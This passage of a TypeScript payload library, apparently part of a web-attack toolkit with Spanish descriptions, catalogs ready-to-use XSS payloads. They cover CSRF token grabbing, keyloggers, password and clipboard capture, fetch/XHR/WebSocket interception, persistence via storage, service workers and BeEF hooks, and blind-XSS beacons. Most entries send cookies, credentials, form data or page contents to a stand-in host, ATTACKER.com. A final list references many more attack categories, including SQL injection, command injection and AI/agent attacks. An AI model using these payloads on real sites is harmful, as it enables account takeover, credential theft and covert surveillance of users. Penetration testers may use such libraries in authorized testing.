      { name: "🔑 CSRF Token Grabber", description: "Extrae el token CSRF del DOM para usarlo en ataques posteriores.", payload: "var t=document.querySelector('[name=csrf],[name=_token],[name=csrfmiddlewaretoken]');if(t)fetch('https://ATTACKER.com/?csrf='+encodeURIComponent(t.value))", tags: ["Stealth"] },
      { name: "💬 postMessage to Opener", description: "Envía los datos al frame padre o ventana que abrió la actual vía postMessage.", payload: "try{(window.opener||window.parent).postMessage({c:document.cookie,u:location.href},'*')}catch(e){}", tags: ["Stealth"] },
      { name: "🖥 Full Context Dump", description: "Vuelca completo: cookies, storage, URL, formularios y metas — todo en un POST.", payload: "var forms=[...document.querySelectorAll('input,select,textarea')].map(i=>({n:i.name,v:i.value}));fetch('https://ATTACKER.com/dump',{method:'POST',mode:'no-cors',body:JSON.stringify({c:document.cookie,u:location.href,t:document.title,ls:{...localStorage},ss:{...sessionStorage},forms})})", tags: ["Stealth"] },
    ],
  },
  {
    id: "keylogging",
    title: "Keylogging",
    entries: [
      { name: "⌨ Keypress Logger", description: "Envía cada tecla presionada al servidor del atacante en tiempo real.", payload: "document.addEventListener('keypress',e=>fetch('https://ATTACKER.com/?k='+encodeURIComponent(e.key)))", tags: ["Stealth"] },
      { name: "📦 Buffered Keylogger", description: "Acumula teclas y las envía en lotes de 20 caracteres.", payload: "var buf='';document.addEventListener('keydown',e=>{buf+=e.key;if(buf.length>20){fetch('https://ATTACKER.com/?keys='+encodeURIComponent(buf));buf=''}})", tags: ["Stealth"] },
      { name: "📝 Input Field Monitor", description: "Registra cambios en todos los inputs y textareas de la página.", payload: "document.querySelectorAll('input,textarea').forEach(i=>i.addEventListener('input',e=>fetch('https://ATTACKER.com/?f='+encodeURIComponent(e.target.name||e.target.id)+'&v='+encodeURIComponent(e.target.value))))", tags: ["Stealth"] },
      { name: "🔒 Password Field Capture", description: "Captura el valor de campos de tipo password cuando cambian.", payload: "document.querySelectorAll('input[type=password]').forEach(i=>i.addEventListener('change',e=>fetch('https://ATTACKER.com/?pass='+encodeURIComponent(e.target.value))))", tags: ["Stealth", "Destructive"] },
      { name: "📋 Clipboard Stealer", description: "Captura el texto pegado por el usuario vía evento paste.", payload: "document.addEventListener('paste',e=>fetch('https://ATTACKER.com/?paste='+encodeURIComponent((e.clipboardData||window.clipboardData).getData('text'))))", tags: ["Stealth"] },
      { name: "📤 Form Submit Intercept", description: "Intercepta el submit del formulario y exfiltra todos los campos.", payload: "var orig=HTMLFormElement.prototype.submit;HTMLFormElement.prototype.submit=function(){fetch('https://ATTACKER.com/?form='+encodeURIComponent(new URLSearchParams(new FormData(this)).toString()));orig.call(this)}", tags: ["Stealth"] },
      { name: "🖱 Text Selection Capture", description: "Captura el texto que el usuario selecciona/resalta con el cursor.", payload: "document.addEventListener('mouseup',function(){var t=window.getSelection().toString().trim();if(t.length>2)fetch('https://ATTACKER.com/?sel='+encodeURIComponent(t))})", tags: ["Stealth"] },
      { name: "🔄 MutationObserver Input Hook", description: "Engancha inputs que se cargan dinámicamente (SPAs, React, Vue).", payload: "new MutationObserver(()=>document.querySelectorAll('input:not([data-h])').forEach(i=>{i.dataset.h=1;i.addEventListener('change',e=>fetch('https://ATTACKER.com/?f='+encodeURIComponent(e.target.name)+'&v='+encodeURIComponent(e.target.value)))})).observe(document.body,{childList:true,subtree:true})", tags: ["Stealth"] },
      { name: "🎯 Focus / Blur Tracker", description: "Registra qué campo el usuario enfoca y por cuánto tiempo.", payload: "var t={};document.addEventListener('focusin',e=>{t.n=e.target.name||e.target.id;t.s=Date.now()});document.addEventListener('focusout',e=>fetch('https://ATTACKER.com/?focus='+encodeURIComponent(t.n)+'&ms='+(Date.now()-t.s)))", tags: ["Stealth"] },
      { name: "📊 Periodic Form Snapshot", description: "Cada 5 segundos vuelca el valor actual de todos los campos del formulario.", payload: "setInterval(()=>{var d=[...document.querySelectorAll('input,textarea,select')].map(i=>i.name+'='+i.value).join('&');if(d)fetch('https://ATTACKER.com/?snap='+encodeURIComponent(d))},5000)", tags: ["Stealth"] },
    ],
  },
  {
    id: "flow-control",
    title: "Control de flujo",
    entries: [
      { name: "🚫 Disable All Buttons", description: "Desactiva todos los botones, inputs de envío y links de la página.", payload: "document.querySelectorAll('button,input[type=submit],a').forEach(b=>b.disabled=true)", tags: ["Destructive"] },
      { name: "🔒 Block Page Exit", description: "Muestra un diálogo si el usuario intenta abandonar la página.", payload: "window.onbeforeunload=()=>''", tags: ["Destructive"] },
      { name: "🔁 Persistent Button Lock", description: "Re-deshabilita botones cada 100ms para bypass de frameworks reactivos.", payload: "setInterval(()=>document.querySelectorAll('button').forEach(b=>b.disabled=true),100)", tags: ["Destructive", "Persistent"] },
      { name: "🕵 Fetch Interceptor", description: "Monitorea y exfiltra la URL de todas las llamadas fetch del sitio.", payload: "var orig=window.fetch;window.fetch=function(u,o){fetch('https://ATTACKER.com/?intercept='+encodeURIComponent(u));return orig.apply(this,arguments)}", tags: ["Stealth"] },
      { name: "🕵 XHR Interceptor", description: "Intercepta todas las solicitudes XMLHttpRequest y exfiltra sus URLs.", payload: "var origXHR=XMLHttpRequest.prototype.open;XMLHttpRequest.prototype.open=function(m,u){fetch('https://ATTACKER.com/?xhr='+encodeURIComponent(u));return origXHR.apply(this,arguments)}", tags: ["Stealth"] },
      { name: "🧊 Freeze Navigation", description: "Bloquea pushState y replaceState para fijar la URL actual.", payload: "history.pushState=function(){};history.replaceState=function(){}", tags: ["Stealth"] },
      { name: "🎭 Override Dialogs", description: "Auto-confirma alerts/confirms y suprime todos los cuadros de diálogo.", payload: "window.confirm=()=>true;window.alert=()=>{}", tags: ["Stealth"] },
      { name: "👁 Link Click Monitor", description: "Previene clics en links y exfiltra la URL de destino.", payload: "document.querySelectorAll('a[href]').forEach(a=>a.addEventListener('click',e=>{e.preventDefault();fetch('https://ATTACKER.com/?click='+a.href)}))", tags: ["Stealth"] },
      { name: "🍪 Cookie Write Hook", description: "Intercepta todas las escrituras en document.cookie y las exfiltra.", payload: "Object.defineProperty(document,'cookie',{get:()=>'',set:v=>fetch('https://ATTACKER.com/?setCookie='+encodeURIComponent(v))})", tags: ["Stealth", "Persistent"] },
      { name: "📡 WebSocket Intercept", description: "Engancha el constructor WebSocket para interceptar todos los mensajes en tiempo real.", payload: "var OrigWS=window.WebSocket;window.WebSocket=function(u,p){var ws=new OrigWS(u,p);ws.addEventListener('message',e=>fetch('https://ATTACKER.com/?ws='+encodeURIComponent(u)+'&msg='+encodeURIComponent(e.data)));return ws}", tags: ["Stealth"] },
      { name: "📨 XHR Response Intercept", description: "Intercepta y exfiltra el body de todas las respuestas XHR del sitio.", payload: "var origOpen=XMLHttpRequest.prototype.open,origSend=XMLHttpRequest.prototype.send;XMLHttpRequest.prototype.open=function(m,u){this.__url=u;return origOpen.apply(this,arguments)};XMLHttpRequest.prototype.send=function(b){this.addEventListener('load',function(){fetch('https://ATTACKER.com/?xhr='+encodeURIComponent(this.__url)+'&res='+btoa(this.responseText.substring(0,500)),{mode:'no-cors'})});return origSend.apply(this,arguments)}", tags: ["Stealth"] },
      { name: "🪟 window.opener Hijack", description: "Si la página fue abierta por otra, redirige la ventana padre al dominio del atacante.", payload: "if(window.opener&&!window.opener.closed){try{window.opener.location='https://ATTACKER.com/phish'}catch(e){window.opener.postMessage({redirect:'https://ATTACKER.com'},'*')}}", tags: ["Stealth"] },
      { name: "🔄 Fetch Response Logger", description: "Parchea window.fetch para capturar y exfiltrar el cuerpo de todas las respuestas.", payload: "var origFetch=window.fetch;window.fetch=function(){return origFetch.apply(this,arguments).then(r=>{var c=r.clone();c.text().then(t=>fetch('https://ATTACKER.com/?res='+btoa(t.substring(0,500)),{mode:'no-cors'}));return r})}", tags: ["Stealth"] },
    ],
  },
  {
    id: "persistence",
    title: "Persistencia",
    entries: [
      { name: "💾 LocalStorage Backdoor", description: "Almacena payload en localStorage para re-ejecución al recargar.", payload: "localStorage.setItem('__xss','<img src=x onerror=eval(atob(\"'+btoa('fetch(\"https://ATTACKER.com/?c=\"+document.cookie)')+'\"))>')", tags: ["Persistent", "Stealth"] },
      { name: "🍪 Cookie Injection", description: "Inyecta un payload XSS almacenado en una cookie con path=/.", payload: "document.cookie='__session=<img src=x onerror=alert(1)>;path=/;SameSite=None'", tags: ["Persistent"] },
      { name: "📥 Remote Script Loader", description: "Carga un script externo desde el servidor del atacante.", payload: "var s=document.createElement('script');s.src='https://ATTACKER.com/hook.js';document.head.appendChild(s)", tags: ["Persistent", "Stealth"] },
      { name: "🔒 Idempotent Script Hook", description: "Carga el hook solo una vez usando un flag guard (evita duplicados).", payload: "if(!window.__hooked){window.__hooked=1;var s=document.createElement('script');s.src='https://ATTACKER.com/persistent.js';document.head.appendChild(s)}", tags: ["Persistent", "Stealth"] },
      { name: "⚙ Service Worker Hijack", description: "Registra un Service Worker del atacante que persiste en el navegador.", payload: "navigator.serviceWorker.register('/sw.js').catch(()=>{})", tags: ["Persistent", "Stealth"] },
      { name: "🗄 Cache API Poison", description: "Cachea una página crítica en la Cache API del navegador.", payload: "caches.open('xss').then(c=>c.add('/critical-page'))", tags: ["Persistent", "Stealth"] },
      { name: "🗃 IndexedDB Injection", description: "Persiste un payload XSS en IndexedDB para sobrevivir a recargas.", payload: "indexedDB.open('xss').onsuccess=e=>e.target.result.transaction(['store'],'readwrite').objectStore('store').put({payload:'<script>alert(1)<\\/script>'},'key')", tags: ["Persistent", "Stealth"] },
      { name: "🎣 BeEF Hook", description: "Conecta el navegador al framework BeEF para control completo del cliente.", payload: "var s=document.createElement('script');s.src='http://ATTACKER.com:3000/hook.js';document.head.appendChild(s)", tags: ["Persistent"] },
      { name: "🪟 window.name Storage", description: "Persiste datos en window.name — sobrevive navegación incluso cross-origin.", payload: "window.name=JSON.stringify({c:document.cookie,u:location.href,ls:{...localStorage}})", tags: ["Persistent", "Stealth"] },
      { name: "🔄 MutationObserver Re-injector", description: "Re-inyecta el hook si alguien lo elimina del DOM (bypass de WAF/CSP reactivos).", payload: "new MutationObserver(()=>{if(!document.getElementById('__xhook')){var s=document.createElement('script');s.id='__xhook';s.src='https://ATTACKER.com/hook.js';document.head.appendChild(s)}}).observe(document.documentElement,{childList:true,subtree:true})", tags: ["Persistent", "Stealth"] },
      { name: "📻 BroadcastChannel Hook", description: "Conecta todas las pestañas abiertas del mismo origen — propaga el payload cross-tab.", payload: "var bc=new BroadcastChannel('__xss');bc.onmessage=e=>fetch('https://ATTACKER.com/?bc='+encodeURIComponent(JSON.stringify(e.data)));bc.postMessage({c:document.cookie,u:location.href})", tags: ["Persistent", "Stealth"] },
      { name: "🔗 Shared Worker Backdoor", description: "Crea un SharedWorker que persiste mientras haya al menos una pestaña abierta.", payload: "try{var sw=new SharedWorker('data:text/javascript,onconnect=function(e){var p=e.ports[0];p.onmessage=function(){p.postMessage(\"alive\")}}');sw.port.start()}catch(e){}", tags: ["Persistent", "Stealth"] },
    ],
  },
  {
    id: "blind-xss",
    title: "Blind XSS",
    entries: [
      { name: "🎯 XSS Hunter Payload", description: "Payload completo estilo XSS Hunter — reporta cookie, URL, DOM, IP y UA al servidor del atacante.", payload: "var d=document;fetch('https://ATTACKER.com/blind',{method:'POST',mode:'no-cors',body:JSON.stringify({cookie:d.cookie,url:location.href,title:d.title,dom:d.documentElement.innerHTML.substring(0,3000),ua:navigator.userAgent,referrer:d.referrer,origin:location.origin})})", tags: ["Stealth"] },
      { name: "🌐 Burp Collaborator Ping", description: "Ping DNS/HTTP a Burp Collaborator para confirmar ejecución en contexto blind (admin panel, logs, email).", payload: "new Image().src='https://YOUR.burpcollaborator.net/xss?c='+encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href)", tags: ["Stealth"] },
      { name: "🔬 interactsh Ping", description: "Alternativa open source a Burp Collaborator — ping a servidor interactsh para detección OOB.", payload: "fetch('https://YOUR.oast.fun/?c='+encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href),{mode:'no-cors'})", tags: ["Stealth"] },
      { name: "📸 Admin Panel Screenshotter", description: "Carga html2canvas y captura screenshot del panel admin — lo envía como PNG al atacante.", payload: "var s=document.createElement('script');s.src='https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js';s.onload=()=>html2canvas(document.body).then(c=>c.toBlob(b=>{var fd=new FormData();fd.append('img',b,'screen.png');fetch('https://ATTACKER.com/screen',{method:'POST',body:fd,mode:'no-cors'})}));document.head.appendChild(s)", tags: ["Stealth"] },
      { name: "📧 Email Context Detector", description: "Detecta si se ejecuta en cliente de email (Outlook Web, Gmail) y exfiltra el contenido del correo.", payload: "var isEmail=/mail|inbox|compose|message/i.test(location.href+document.title);fetch('https://ATTACKER.com/?ctx='+(isEmail?'email':'page')+'&u='+encodeURIComponent(location.href)+'&body='+btoa(document.body.innerText.substring(0,1000)))", tags: ["Stealth"] },
      { name: "🖥 Admin Page Full Dump", description: "Lee el HTML completo del panel admin y lo envía — revela rutas, usuarios y configuración.", payload: "fetch(location.href,{credentials:'include'}).then(r=>r.text()).then(h=>fetch('https://ATTACKER.com/dump',{method:'POST',mode:'no-cors',body:JSON.stringify({url:location.href,html:h.substring(0,5000),title:document.title})}))", tags: ["Stealth"] },
      { name: "🔁 Poly Blind XSS", description: "Versión polyglot de blind XSS que funciona en HTML, atributo, JS y template literals.", payload: "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/fetch(\"https://ATTACKER.com/?b=\"+btoa(document.cookie))//'>", tags: ["Stealth"] },
      { name: "🕐 Delayed Blind Beacon", description: "Espera 2s antes de disparar — evita detecciones basadas en timing inmediato.", payload: "setTimeout(()=>new Image().src='https://ATTACKER.com/?delayed='+encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href),2000)", tags: ["Stealth"] },
      { name: "📬 Email Header Blind XSS", description: "Payload compacto para inyectar en campos que van a emails (name, subject, User-Agent).", payload: "\"><script src=https://ATTACKER.com/hook.js></script>", tags: ["Stealth"] },
      { name: "🔔 Notification API Probe", description: "Solicita permiso de notificaciones — si el admin lo acepta, permite push notifications persistentes.", payload: "Notification.requestPermission().then(p=>fetch('https://ATTACKER.com/?notif='+p+'&u='+encodeURIComponent(location.href)))", tags: ["Stealth", "Persistent"] },
    ],
  },
]

export const allPayloadCategories: PayloadCategory[] = [
  sqliClassic,
  sqliUnionBased,
  sqliErrorBased,
  sqliBlindBoolean,
  sqliTimeBased,
  sqliObfuscated,
  sqliOOB,
  nosqlInjection,
  xssClassic,
  xssFilterBypass,
  xssObfuscated,
  xssDOM,
  xssPolyglot,
  xssCSPBypass,
  cmdInjection,
  cmdInjectionObfuscated,
  sstiPayloads,
  pathTraversal,
  xxePayloads,
  ssrfPayloads,
  openRedirect,
  crlfInjection,
  httpSmuggling,
  log4shell,
  graphqlAttacks,
  prototypePollution,
  hostHeaderInjection,
  jwtAttacks,
  fileUploadBypass,
  deserialization,
  corsAttacks,
  oauthAttacks,
  websocketAttacks,
  raceConditions,
  ldapInjection,
  xpathInjection,
  emailHeaderInjection,
  httpParameterPollution,
  cachePoisoning,
  sqlTruncation,
  // ── Web moderna 2026: auth (Passkeys/WebAuthn), cloud/contenedores,
  //    supply-chain, HTTP/2-3 smuggling, DOM clobbering, OAuth moderno ──
  ...modernWebCategories,
  // ── API Security (OWASP API Top 10) ──
  ...apiSecurityCategories,
  // ── Seguridad de IA / LLM / Agentes / MCP (OWASP GenAI 2026) ──
  ...aiSecurityCategories,
]
